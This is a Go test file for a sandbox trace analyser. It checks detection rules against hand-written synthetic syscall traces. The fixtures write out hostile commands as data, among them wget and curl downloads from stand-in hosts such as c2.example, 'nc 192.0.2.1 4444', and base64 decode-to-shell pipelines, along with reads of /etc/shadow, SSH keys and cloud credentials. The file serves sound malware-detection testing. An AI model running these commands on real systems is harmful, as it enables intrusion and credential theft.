package trace

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// All traces here are synthetic and written by hand.

func fixture(t *testing.T, name string) []byte {
	t.Helper()
	data, err := os.ReadFile("testdata/" + name)
	require.NoError(t, err)
	return data
}

// line returns an event of process 20 at the given second. rest starts with the
// class.
func line(second int, rest string) string {
	return fmt.Sprintf(`{"ts":"2026-01-01T12:%02d:%02dZ","pid":20,"ppid":7,"tid":20,"comm":"sample","class":%s}`+"\n", second/60, second%60, rest)
}

// from changes the process of a line.
func from(pid, ppid int, text string) string {
	return strings.Replace(text, `"pid":20,"ppid":7`, fmt.Sprintf(`"pid":%d,"ppid":%d`, pid, ppid), 1)
}

func run(path string, argv ...string) string {
	args, _ := json.Marshal(argv)
	return line(0, fmt.Sprintf(`"process_exec","path":%q,"argv":%s,"cwd":"/tmp/work","result":0`, path, args))
}

func open(path, flags string) string {
	return line(0, fmt.Sprintf(`"file_open","path":%q,"flags":%q,"result":3`, path, flags))
}

func severitiesOf(result *Result) map[string]string {
	found := make(map[string]string)
	for _, alert := range result.Summary.Alerts {
		found[alert.Rule] = alert.Severity
	}
	return found
}

func TestAnalyze_Dropper(t *testing.T) {
	result := Analyze(fixture(t, "dropper.ndjson"), false, Options{})
	summary := result.Summary
	assert.Equal(t, 18, summary.Events)
	assert.Equal(t, 1, summary.UnknownClasses)
	assert.Equal(t, 1, summary.MalformedLines)
	assert.False(t, summary.Truncated)
	assert.Equal(t, 1, summary.Classes[ClassDNSQuery], "it comes from the payload")
	assert.Zero(t, summary.Classes[ClassNetSendto])
	assert.Equal(t, SeverityCritical, summary.MaxSeverity)
	assert.Equal(t, map[string]string{
		RuleMemfdExec:           SeverityCritical,
		RuleExecFromTmp:         SeverityHigh,
		RuleDownloaderExec:      SeverityHigh,
		RuleSensitiveFileAccess: SeverityHigh,
		RulePersistenceAttempt:  SeverityHigh,
		RuleOutboundConnect:     SeverityMedium,
		RuleDNSQuery:            SeverityLow,
	}, severitiesOf(result))
	assert.Equal(t, RuleMemfdExec, summary.Alerts[0].Rule, "the most severe comes first")
	for _, alert := range summary.Alerts {
		assert.Equal(t, 1, alert.Count, "%s: neither the agent nor the start of the sample count", alert.Rule)
		assert.NotEmpty(t, alert.Title)
		assert.False(t, alert.FirstTs.IsZero())
	}

	details := make(map[string]string)
	for _, notable := range summary.Notable {
		details[notable.Rule] = notable.Detail
	}
	assert.Equal(t, "/usr/bin/wget: wget hxxp://198[.]51[.]100[.]7/a", details[RuleDownloaderExec])
	assert.Equal(t, "198[.]51[.]100[.]7 port 80", details[RuleOutboundConnect])
	assert.Equal(t, "c2[.]example", details[RuleDNSQuery])

	assert.Equal(t, []Process{
		{20, 7, "/tmp/run-1/sample"},
		{21, 20, "wget http://198.51.100.7/a"},
		{22, 20, "/tmp/stage2 -q"},
		{23, 22, "kworker"},
	}, result.Processes)
	assert.Equal(t, []File{{Path: "/tmp/stage2", Bytes: 4096}}, result.Files)
	assert.Equal(t, []Connection{
		{Protocol: "tcp", Address: "198.51.100.7", Port: 80, PID: 21},
		{Protocol: "udp", Address: "192.0.2.53", Port: 53, PID: 20},
	}, result.Connections)
}

func TestAnalyze_EveryClass(t *testing.T) {
	result := Analyze(fixture(t, "classes.ndjson"), false, Options{})
	assert.Zero(t, result.Summary.MalformedLines)
	for _, class := range Classes {
		assert.Equal(t, 1, result.Summary.Classes[class], class)
	}
	// Reading accounts, local sockets and ordinary memory are no alerts.
	assert.Equal(t, map[string]string{
		RuleDNSQuery: SeverityLow, RulePtraceUse: SeverityMedium, RuleModuleLoadAttempt: SeverityHigh,
	}, severitiesOf(result))
}

func TestSchema_AcceptsTheFixtures(t *testing.T) {
	for text := range strings.Lines(string(fixture(t, "classes.ndjson"))) {
		var document map[string]any
		require.NoError(t, json.Unmarshal([]byte(text), &document))
		assert.Empty(t, parser.ValidateDocument("sandbox-trace.schema.json", document), text)
		document["class"] = "other"
		assert.NotEmpty(t, parser.ValidateDocument("sandbox-trace.schema.json", document))
	}
	assert.NotEmpty(t, parser.ValidateDocument("sandbox-trace.schema.json", map[string]any{
		"ts": "2026-01-01T12:00:00Z", "pid": 1, "ppid": 0, "tid": 1, "comm": "a", "class": "file_rename", "from": "/a",
	}))
}

func TestRules(t *testing.T) {
	exec := func(rest string) string { return line(0, `"process_exec","cwd":"/",`+rest) }
	for name, tc := range map[string]struct {
		trace    string
		rule     string
		severity string // empty when the rule must not match
	}{
		"exec from /tmp":           {run("/tmp/a", "a"), RuleExecFromTmp, SeverityHigh},
		"exec from /dev/shm":       {run("/dev/shm/a", "a"), RuleExecFromTmp, SeverityHigh},
		"exec from /var/tmp":       {run("/var/tmp/x/../a", "a"), RuleExecFromTmp, SeverityHigh},
		"relative exec":            {run("./a", "./a"), RuleExecFromTmp, SeverityHigh},
		"failed exec":              {exec(`"path":"/tmp/a","argv":["a"],"result":-13`), RuleExecFromTmp, SeverityHigh},
		"exec through ..":          {run("/tmp/../bin/ls", "ls"), RuleExecFromTmp, ""},
		"exec of a similar path":   {run("/tmpfiles/a", "a"), RuleExecFromTmp, ""},
		"downloader":               {run("/usr/bin/nc", "nc", "192.0.2.1", "4444"), RuleDownloaderExec, SeverityMedium},
		"downloader with URL":      {run("/usr/bin/curl", "curl", "-s", "HTTPS://c2.example/a"), RuleDownloaderExec, SeverityHigh},
		"downloader in busybox":    {run("/bin/busybox", "wget", "http://c2.example/a"), RuleDownloaderExec, SeverityHigh},
		"downloader after busybox": {run("/bin/busybox", "busybox", "tftp", "-g"), RuleDownloaderExec, SeverityMedium},
		"applet of the same shell": {run("/proc/self/exe", "wget", "-q"), RuleDownloaderExec, SeverityMedium},
		"text that names one":      {run("/bin/echo", "echo", "wget http://c2.example"), RuleDownloaderExec, ""},
		"python code":              {run("/usr/bin/python3.12", "python3.12", "-W", "ignore", "-c", "print()"), RuleInterpreterExec, SeverityLow},
		"perl code":                {run("/usr/bin/perl", "perl", "-MSocket", "-ne", "print"), RuleInterpreterExec, SeverityLow},
		"shell code":               {run("/bin/sh", "sh", "-ec", "id"), RuleInterpreterExec, SeverityLow},
		"php code":                 {run("/usr/bin/php", "php", "-d", "x=y", "-r", "echo 1;"), RuleInterpreterExec, SeverityLow},
		"python script":            {run("/usr/bin/python3", "python3", "a.py", "-c"), RuleInterpreterExec, ""},
		"python module":            {run("/usr/bin/python3", "python3", "-m", "http.server"), RuleInterpreterExec, ""},
		"perl module name":         {run("/usr/bin/perl", "perl", "-MEnglish", "a.pl"), RuleInterpreterExec, ""},
		"shell long option":        {run("/bin/bash", "bash", "--norc", "a.sh"), RuleInterpreterExec, ""},

		"base64 pipeline in code":    {run("/bin/sh", "sh", "-c", "echo aWQ= | base64 -d | sh"), RuleBase64DecodeExec, SeverityHigh},
		"base64 through gunzip":      {run("/bin/sh", "sh", "-c", "base64 --decode a|gunzip|/bin/bash"), RuleBase64DecodeExec, SeverityHigh},
		"base64 substitution":        {run("/bin/sh", "sh", "-c", `eval "$(echo aWQ= | base64 -d)"`), RuleBase64DecodeExec, SeverityHigh},
		"base64 in python":           {run("/usr/bin/python3", "python3", "-c", "exec(base64.b64decode('aWQ='))"), RuleBase64DecodeExec, SeverityHigh},
		"base64 in perl":             {run("/usr/bin/perl", "perl", "-e", "eval(decode_base64('aWQ='))"), RuleBase64DecodeExec, SeverityHigh},
		"base64 only decoded":        {run("/bin/sh", "sh", "-c", "echo aWQ= | base64 -d > /tmp/a"), RuleBase64DecodeExec, ""},
		"base64 in a variable":       {run("/bin/sh", "sh", "-c", "x=$(echo aWQ= | base64 -d)"), RuleBase64DecodeExec, ""},
		"base64 encoded":             {run("/bin/sh", "sh", "-c", "base64 a | sh"), RuleBase64DecodeExec, ""},
		"base64 pipeline, processes": {from(30, 20, run("/usr/bin/base64", "base64", "-d")) + from(31, 20, run("/bin/sh", "sh")), RuleBase64DecodeExec, SeverityHigh},
		"the other order":            {from(31, 20, run("/bin/sh", "sh", "-s")) + from(30, 20, run("/usr/bin/openssl", "openssl", "enc", "-base64", "-d")), RuleBase64DecodeExec, SeverityHigh},
		"another parent":             {from(30, 20, run("/usr/bin/base64", "base64", "-d")) + from(31, 21, run("/bin/sh", "sh")), RuleBase64DecodeExec, ""},
		"much later":                 {from(30, 20, run("/usr/bin/base64", "base64", "-d")) + strings.Replace(from(31, 20, run("/bin/sh", "sh")), "12:00:00", "12:01:00", 1), RuleBase64DecodeExec, ""},
		"decoded file executed": {from(30, 20, open("/opt/a", "O_WRONLY|O_CREAT")) + from(30, 20, run("/usr/bin/base64", "base64", "-d")) +
			line(1, `"file_rename","from":"/opt/a","to":"/opt/b","result":0`) + run("/opt/b", "b"), RuleBase64DecodeExec, SeverityHigh},
		"decoded script executed": {from(30, 20, open("/tmp/work/a", "O_WRONLY|O_CREAT")) + from(30, 20, run("/usr/bin/base64", "base64", "-d")) +
			run("/bin/sh", "sh", "a"), RuleBase64DecodeExec, SeverityHigh},

		"memfd":              {line(0, `"memfd_create","name":"","result":4`) + run("/proc/20/fd/4", "x"), RuleMemfdExec, SeverityCritical},
		"memfd by name":      {run("/memfd:x (deleted)", "x"), RuleMemfdExec, SeverityCritical},
		"memfd in /dev/fd":   {line(0, `"memfd_create","name":"a"`) + run("/dev/fd/4", "x"), RuleMemfdExec, SeverityCritical},
		"fd without a memfd": {run("/proc/self/fd/4", "x"), RuleMemfdExec, ""},
		"memfd that failed":  {line(0, `"memfd_create","name":"a","result":-38`) + run("/proc/self/fd/4", "x"), RuleMemfdExec, ""},

		"shadow":                {open("/etc/shadow", "O_RDONLY"), RuleSensitiveFileAccess, SeverityHigh},
		"passwd written":        {open("/etc/passwd", "O_RDWR"), RuleSensitiveFileAccess, SeverityHigh},
		"passwd replaced":       {line(0, `"file_rename","from":"/tmp/p","to":"/etc/passwd"`), RuleSensitiveFileAccess, SeverityHigh},
		"passwd read":           {open("/etc/passwd", "O_RDONLY"), RuleSensitiveFileAccess, ""},
		"SSH key":               {open("/root/.ssh/id_ed25519", "O_RDONLY"), RuleSensitiveFileAccess, SeverityHigh},
		"sudoers":               {open("/etc/sudoers.d/x", "O_RDONLY"), RuleSensitiveFileAccess, SeverityHigh},
		"crontab":               {open("/var/spool/cron/crontabs/root", "O_RDONLY"), RuleSensitiveFileAccess, SeverityHigh},
		"cloud credentials":     {line(0, `"file_read","path":"/home/u/.aws/credentials","bytes":1`), RuleSensitiveFileAccess, SeverityHigh},
		"file behind an fd":     {open("/etc/shadow", "O_RDONLY") + line(0, `"file_read","fd":3,"bytes":1`), RuleSensitiveFileAccess, SeverityHigh},
		"ordinary file":         {open("/etc/hosts", "O_RDWR"), RuleSensitiveFileAccess, ""},
		"cron":                  {open("/etc/cron.d/a", "O_WRONLY"), RulePersistenceAttempt, SeverityHigh},
		"systemd unit":          {line(0, `"file_rename","from":"/tmp/a","to":"/etc/systemd/system/a.service"`), RulePersistenceAttempt, SeverityHigh},
		"rc file":               {open("/etc/rc.local", "O_WRONLY|O_APPEND"), RulePersistenceAttempt, SeverityHigh},
		".bashrc":               {line(0, `"file_write","path":"/home/u/.bashrc","bytes":9`), RulePersistenceAttempt, SeverityHigh},
		".bashrc read":          {open("/home/u/.bashrc", "O_RDONLY"), RulePersistenceAttempt, ""},
		"ptrace":                {line(0, `"ptrace","request":"PTRACE_TRACEME"`), RulePtraceUse, SeverityMedium},
		"ptrace attach":         {line(0, `"ptrace","request":"PTRACE_ATTACH","target_pid":9`), RulePtraceUse, SeverityHigh},
		"ptrace poke":           {line(0, `"ptrace","request":"PTRACE_POKETEXT","target_pid":9`), RulePtraceUse, SeverityHigh},
		"module":                {line(0, `"module_load","name":"a","result":-1`), RuleModuleLoadAttempt, SeverityHigh},
		"wx mmap":               {line(0, `"mem_map_exec","prot":"PROT_READ|PROT_WRITE|PROT_EXEC","flags":"MAP_ANONYMOUS","length":1,"wx":true`), RuleWXMapping, SeverityHigh},
		"wx mprotect":           {line(0, `"mem_protect","prot":"PROT_WRITE|PROT_EXEC"`), RuleWXMapping, SeverityHigh},
		"executable only":       {line(0, `"mem_protect","prot":"PROT_READ|PROT_EXEC","wx":false`), RuleWXMapping, ""},
		"connect":               {line(0, `"net_connect","family":"AF_INET6","address":"2001:db8::1","port":443,"result":-101`), RuleOutboundConnect, SeverityMedium},
		"UDP send":              {line(0, `"net_sendto","address":"192.0.2.1","port":123,"bytes":1`), RuleOutboundConnect, SeverityMedium},
		"loopback":              {line(0, `"net_connect","family":"AF_INET","address":"127.0.0.1","port":80`), RuleOutboundConnect, ""},
		"local socket":          {line(0, `"net_connect","family":"AF_UNIX","address":"/run/a","port":0`), RuleOutboundConnect, ""},
		"DNS":                   {line(0, `"dns_query","name":"c2.example"`), RuleDNSQuery, SeverityLow},
		"port 53, but no query": {line(0, `"net_sendto","address":"192.0.2.1","port":53,"bytes":3,"payload":"AAAA"`), RuleDNSQuery, ""},
		"listen":                {line(0, `"net_listen","family":"AF_INET"`), RuleListenerOpen, SeverityMedium},
		"bind":                  {line(0, `"net_bind","family":"AF_INET","address":"0.0.0.0","port":4444`), RuleListenerOpen, SeverityMedium},
		"bind of a client":      {line(0, `"net_bind","family":"AF_INET","address":"0.0.0.0","port":0`), RuleListenerOpen, ""},
	} {
		t.Run(name, func(t *testing.T) {
			result := Analyze([]byte(tc.trace), false, Options{})
			require.Zero(t, result.Summary.MalformedLines)
			assert.Equal(t, tc.severity, severitiesOf(result)[tc.rule])
		})
	}
}

func TestRules_MassFileChange(t *testing.T) {
	options := Options{MassFileChanges: 10, MassFileWindow: 5 * time.Second}
	changes := func(count, perSecond int, format string) string {
		var out strings.Builder
		for i := range count {
			out.WriteString(line(i/perSecond, fmt.Sprintf(format, i)))
		}
		return out.String()
	}
	for name, tc := range map[string]struct {
		trace string
		count int
	}{
		"renames":            {changes(11, 11, `"file_rename","from":"/home/u/%d","to":"/home/u/x","result":0`), 11},
		"unlinks":            {changes(30, 10, `"file_unlink","path":"/home/u/%d"`), 30},
		"writes":             {changes(11, 11, `"file_write","path":"/home/u/%d","bytes":1`), 11},
		"exactly the limit":  {changes(10, 10, `"file_unlink","path":"/home/u/%d"`), 0},
		"slowly":             {changes(30, 1, `"file_unlink","path":"/home/u/%d"`), 0},
		"one file":           {changes(30, 30, `"file_write","path":"/home/u/a","bytes":%d`), 0},
		"failures":           {changes(30, 30, `"file_unlink","path":"/home/u/%d","result":-30`), 0},
		"devices":            {changes(30, 30, `"file_write","path":"/dev/%d","bytes":1`), 0},
		"not known by names": {changes(30, 30, `"file_write","fd":%d,"bytes":1`), 0},
	} {
		t.Run(name, func(t *testing.T) {
			summary := Analyze([]byte(tc.trace), false, options).Summary
			if tc.count == 0 {
				assert.NotContains(t, severitiesOf(&Result{Summary: summary}), RuleMassFileChange)
				return
			}
			require.Len(t, summary.Alerts, 1)
			assert.Equal(t, RuleMassFileChange, summary.Alerts[0].Rule)
			assert.Equal(t, SeverityHigh, summary.Alerts[0].Severity)
			assert.Equal(t, tc.count, summary.Alerts[0].Count)
			assert.Equal(t, time.Date(2026, 1, 1, 12, 0, 0, 0, time.UTC), summary.Alerts[0].FirstTs)
		})
	}
}

func TestAnalyze_AgentIsOnlyTrustedWhileNobodyControlsIt(t *testing.T) {
	agent := from(7, 1, run("/detonation-agent", "/detonation-agent"))
	reads := from(7, 1, open("/etc/shadow", "O_RDONLY"))
	for name, tc := range map[string]struct {
		trace   string
		matches bool
	}{
		"agent":                       {agent + reads, false},
		"no agent":                    {reads, true},
		"agent is traced":             {agent + line(0, `"ptrace","request":"PTRACE_SEIZE","target_pid":7`) + reads, true},
		"memory of the agent changed": {agent + open("/proc/7/mem", "O_RDWR") + reads, true},
		"agent executes another":      {agent + from(7, 1, run("/bin/cat", "cat")) + reads, true},
		"another file with its name":  {from(7, 1, run("/tmp/detonation-agent", "/detonation-agent")) + reads, true},
		"second agent":                {agent + run("/detonation-agent", "/detonation-agent") + open("/etc/shadow", "O_RDONLY"), true},
	} {
		t.Run(name, func(t *testing.T) {
			_, found := severitiesOf(Analyze([]byte(tc.trace), false, Options{}))[RuleSensitiveFileAccess]
			assert.Equal(t, tc.matches, found)
		})
	}

	// Only the first start is the work of the agent.
	sample := run("/tmp/run-1/sample", "sample")
	assert.Empty(t, Analyze([]byte(agent+sample), false, Options{}).Summary.Alerts)
	assert.NotEmpty(t, Analyze([]byte(agent+sample+sample), false, Options{}).Summary.Alerts)
}

func TestAnalyze_Limits(t *testing.T) {
	good := line(0, `"file_unlink","path":"/a"`)
	t.Run("too many lines", func(t *testing.T) {
		summary := Analyze([]byte(strings.Repeat(good, 5)), false, Options{MaxEvents: 3}).Summary
		assert.Equal(t, 3, summary.Events)
		assert.True(t, summary.Truncated)
		assert.False(t, Analyze([]byte(strings.Repeat(good, 3)), false, Options{MaxEvents: 3}).Summary.Truncated)
	})
	t.Run("long line", func(t *testing.T) {
		long := line(0, `"file_unlink","path":"/`+strings.Repeat("a", MaxLineBytes)+`"`)
		summary := Analyze([]byte(long+good), false, Options{}).Summary
		assert.Equal(t, 1, summary.Events)
		assert.Equal(t, 1, summary.MalformedLines)
	})
	t.Run("last line is not complete", func(t *testing.T) {
		summary := Analyze([]byte(good+good[:20]), false, Options{}).Summary
		assert.Equal(t, 1, summary.Events)
		assert.Zero(t, summary.MalformedLines)
		assert.True(t, summary.Truncated)
	})
	t.Run("cut off by the caller", func(t *testing.T) {
		assert.True(t, Analyze([]byte(good), true, Options{}).Summary.Truncated)
	})
	t.Run("long values are cut", func(t *testing.T) {
		result := Analyze([]byte(line(0, `"file_write","bytes":9223372036854775807,"path":"/`+strings.Repeat("é", 4000)+`"`)+
			line(0, `"file_write","bytes":9223372036854775807,"path":"/`+strings.Repeat("é", 4000)+`"`)), false, Options{})
		require.Len(t, result.Files, 1)
		assert.LessOrEqual(t, len(result.Files[0].Path), 512)
		assert.Positive(t, result.Files[0].Bytes)
	})
	t.Run("too many observations", func(t *testing.T) {
		var trace strings.Builder
		for i := range maxObserved + 1 {
			trace.WriteString(run("/bin/echo", "echo", fmt.Sprint(i)))
			trace.WriteString(line(i, fmt.Sprintf(`"file_write","path":"/a/%d","bytes":1`, i)))
			trace.WriteString(line(i, fmt.Sprintf(`"net_connect","address":"192.0.2.1","port":%d`, i+1)))
		}
		result := Analyze([]byte(trace.String()), false, Options{})
		assert.True(t, result.Summary.Truncated)
		assert.Len(t, result.Processes, maxObserved)
		assert.Len(t, result.Files, maxObserved)
		assert.Len(t, result.Connections, maxObserved)
		assert.Len(t, result.Summary.Notable, maxNotablePerRule)
	})
	t.Run("empty", func(t *testing.T) {
		assert.Zero(t, Analyze([]byte("\n \n"), false, Options{}).Summary.Events)
	})
}

func TestAnalyze_BadLines(t *testing.T) {
	good := `"file_unlink","path":"/a"`
	for name, text := range map[string]string{
		"no JSON":         "event\n",
		"array":           "[]\n",
		"null":            "null\n",
		"no class":        `{"pid":1}` + "\n",
		"bad UTF-8":       line(0, `"file_unlink","path":"/`+"\xff\xfe"+`"`),
		"two objects":     strings.TrimSpace(line(0, good)) + line(0, good),
		"wrong type":      line(0, `"file_unlink","path":1`),
		"no path":         line(0, `"file_unlink"`),
		"no time":         strings.Replace(line(0, good), `"ts"`, `"other"`, 1),
		"bad time":        strings.Replace(line(0, good), "2026-01-01T", "yesterday ", 1),
		"no process":      from(0, 0, line(0, good)),
		"negative parent": from(1, -1, line(0, good)),
		"port":            line(0, `"net_connect","address":"192.0.2.1","port":65536`),
		"negative bytes":  line(0, `"file_write","path":"/a","bytes":-1`),
		"negative fd":     line(0, `"file_write","fd":-1`),
		"write to what":   line(0, `"file_write","bytes":1`),
		"exit code":       line(0, `"process_exit"`),
		"rename target":   line(0, `"file_rename","from":"/a"`),
		"socket family":   line(0, `"net_socket","type":"SOCK_STREAM"`),
		"connect target":  line(0, `"net_connect","port":1`),
		"DNS name":        line(0, `"dns_query"`),
		"memory":          line(0, `"mem_protect","length":1`),
		"ptrace request":  line(0, `"ptrace","target_pid":1`),
		"payload":         line(0, `"net_sendto","payload":"%"`),
	} {
		t.Run(name, func(t *testing.T) {
			summary := Analyze([]byte(text+line(0, good)), false, Options{}).Summary
			assert.Equal(t, 1, summary.MalformedLines)
			assert.Equal(t, 1, summary.Events, "the next line is still read")
		})
	}
}

func TestAnalyze_HostileText(t *testing.T) {
	name := `/tmp/\u001b[2J\u202e\nhttp://c2.example/`
	result := Analyze([]byte(line(0, `"process_exec","path":"`+name+`","argv":["`+name+`"],"cwd":"/"`)), false, Options{})
	require.NotEmpty(t, result.Summary.Notable)
	for _, notable := range result.Summary.Notable {
		assert.NotContains(t, notable.Detail, "\x1b")
		assert.NotContains(t, notable.Detail, "\n")
		assert.NotContains(t, notable.Detail, "\u202e")
		assert.Contains(t, notable.Detail, "c2[.]example")
		assert.LessOrEqual(t, len(notable.Detail), 2*maxDetailBytes)
	}
}

func TestConnections(t *testing.T) {
	socket := func(kind string, fd int) string {
		return line(0, fmt.Sprintf(`"net_socket","family":"AF_INET","type":%q,"result":%d`, kind, fd))
	}
	connect := func(fd, port, result int) string {
		return line(0, fmt.Sprintf(`"net_connect","fd":%d,"family":"AF_INET","address":"::ffff:192.0.2.1","port":%d,"result":%d`, fd, port, result))
	}
	result := Analyze([]byte(connect(1, 1, 0)+socket("SOCK_STREAM|SOCK_CLOEXEC", 3)+socket("SOCK_DGRAM", 4)+
		connect(3, 2, -115)+connect(3, 2, 0)+connect(4, 3, 0)+connect(9, 4, 0)+socket("SOCK_RAW", 5)+connect(5, 5, 0)), false, Options{})
	assert.Equal(t, []Connection{
		{Protocol: ProtocolUnknown, Address: "192.0.2.1", Port: 1, PID: 20},
		{Protocol: "tcp", Address: "192.0.2.1", Port: 2, PID: 20, Established: true},
		{Protocol: "udp", Address: "192.0.2.1", Port: 3, PID: 20},
		{Protocol: "udp", Address: "192.0.2.1", Port: 4, PID: 20},
		{Protocol: ProtocolUnknown, Address: "192.0.2.1", Port: 5, PID: 20},
	}, result.Connections)
}

func TestQuestionName(t *testing.T) {
	header := "\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
	query := header + "\x02c2\x07example\x00\x00\x01\x00\x01"
	assert.Equal(t, "c2.example", questionName([]byte(query)))
	for name, payload := range map[string]string{
		"empty":          "",
		"header only":    header,
		"response":       "\x12\x34\x81" + query[3:],
		"no question":    "\x12\x34\x01\x00\x00\x00" + query[6:],
		"other opcode":   "\x12\x34\x29" + query[3:],
		"cut name":       query[:18],
		"cut question":   query[:len(query)-1],
		"compression":    header + "\xc0\x0c\x00\x01\x00\x01",
		"control bytes":  header + "\x02\x1b[\x00\x00\x01\x00\x01",
		"dot in a label": header + "\x03a.b\x00\x00\x01\x00\x01",
		"long name":      header + strings.Repeat("\x3f"+strings.Repeat("a", 63), 4) + "\x00\x00\x01\x00\x01",
		"root":           header + "\x00\x00\x01\x00\x01",
	} {
		assert.Empty(t, questionName([]byte(payload)), name)
	}

	overTCP := base64.StdEncoding.EncodeToString([]byte("\x00\x1c" + query))
	summary := Analyze([]byte(line(0, `"net_sendto","address":"192.0.2.1","port":53,"bytes":30,"payload":"`+overTCP+`"`)), false, Options{}).Summary
	assert.Equal(t, 1, summary.Classes[ClassDNSQuery])
}
